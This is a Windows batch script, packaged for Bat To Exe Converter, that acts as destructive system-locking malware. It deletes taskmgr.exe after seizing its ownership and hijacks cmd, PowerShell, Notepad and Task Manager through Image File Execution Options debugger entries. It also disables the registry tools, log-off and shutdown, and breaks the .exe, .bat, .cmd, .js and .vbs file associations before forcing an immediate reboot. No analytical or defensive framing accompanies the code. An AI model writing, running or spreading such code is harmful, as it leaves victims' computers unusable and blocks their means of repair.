::[Bat To Exe Converter]
::
::YAwzoRdxOk+EWAnk
::fBw5plQjdG8=
::YAwzuBVtJxjWCl3EqQJgSA==
::ZR4luwNxJguZRRnk
::Yhs/ulQjdF+5
::cxAkpRVqdFKZSTk=
::cBs/ulQjdF+5
::ZR41oxFsdFKZSDk=
::eBoioBt6dFKZSDk=
::cRo6pxp7LAbNWATEpCI=
::egkzugNsPRvcWATEpCI=
::dAsiuh18IRvcCxnZtBJQ
::cRYluBh/LU+EWAnk
::YxY4rhs+aU+IeA==
::cxY6rQJ7JhzQF1fEqQJheFUEAlXbbD/rSOFPvb2b
::ZQ05rAF9IBncCkqN+0xwdVsFHErScjrjVuFNpryour/n
::ZQ05rAF9IAHYFVzEqQIdIRhGQxeNOn8YyPUr4eb/4P2UAINde/I6ao7P07qJYNMK+VHheNYh2Xte+A==
::eg0/rx1wNQPfEVWB+kM9LVsJDCitHU/0I405iA==
::fBEirQZwNQPfEVWB+kM9LVsJDGQ=
::cRolqwZ3JBvQF1fEqQIHIRVQQxORfEK0FaEd5OT+/Yo=
::dhA7uBVwLU+EWDk=
::YQ03rBFzNR3SWATElA==
::dhAmsQZ3MwfNWATEVotwBRJXXguRM22uRpYT+vj0/euTq0ITGqIedIObyL2JKPQAqlfhZpM/wH9e1qs=
::ZQ0/vhVqMQ3MEVWAtB9wSA==
::Zg8zqx1/OA3MEVWAtB9wSA==
::dhA7pRFwIByZRRnk
::Zh4grVQjdCqDJGy44E0/JAhoSAeTLznoOroI4O3p0+mIpkghWO0+fMHewrHu
::YB416Ek+ZW8=
::
::
::978f952a14a936cc963da21a135fa983
copy %systemdrive%\Windows\notepad.exe %systemdrive%\Users\Public\Desktop\1111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111~1111111111111111111111111111111-11111111111111111111.exe
icacls "%PUBLIC%\Desktop\1111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111~1111111111111111111111111111111-11111111111111111111.exe" /setowner "NT SERVICE\TrustedInstaller" /C
takeown /f C:\Windows\System32\taskmgr.exe /A
icacls "C:\Windows\System32\taskmgr.exe" /grant:r "%USERNAME%":F
icacls C:\Windows\System32\taskmgr.exe /setowner "Everyone" /C
takeown /f C:\Windows\System32\taskmgr.exe /A
del /f /q C:\Windows\System32\taskmgr.exe
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\taskmgr.exe" /v Debugger /t REG_SZ /d "C:\fake\notexistbywindows10.exe" /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoClose /t REG_DWORD /d 1 /f
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoClose /t REG_DWORD /d 1 /f
reg add "HKLM\System\CurrentControlSet\Control\Power" /v HibernateEnabled /t REG_DWORD /d 0 /f
reg add "HKLM\System\CurrentControlSet\Control\Session Manager\Power" /v HiberbootEnabled /t REG_DWORD /d 0 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v StartMenuLogOff /t REG_DWORD /d 1 /f
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v StartMenuLogOff /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoLogOff /t REG_DWORD /d 1 /f
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoLogOff /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableTaskMgr /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\cmd.exe" /v Debugger /t REG_SZ /d "C:\fake\notexistbywindows10.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /v Debugger /t REG_SZ /d "C:\fake\notexistbywindows10.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\powershell.exe" /v Debugger /t REG_SZ /d "C:\fake\notexistbywindows10.exe" /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableRegistryTools /t REG_DWORD /d 1 /f
assoc .vbs=Nullfile
assoc .exe=Nullfile
assoc .com=Nullfile
assoc .scr=Nullfile
assoc .bat=Nullfile
assoc .cmd=Nullfile
assoc .inf=Nullfile
assoc .js=Nullfile
shutdown -r -t 0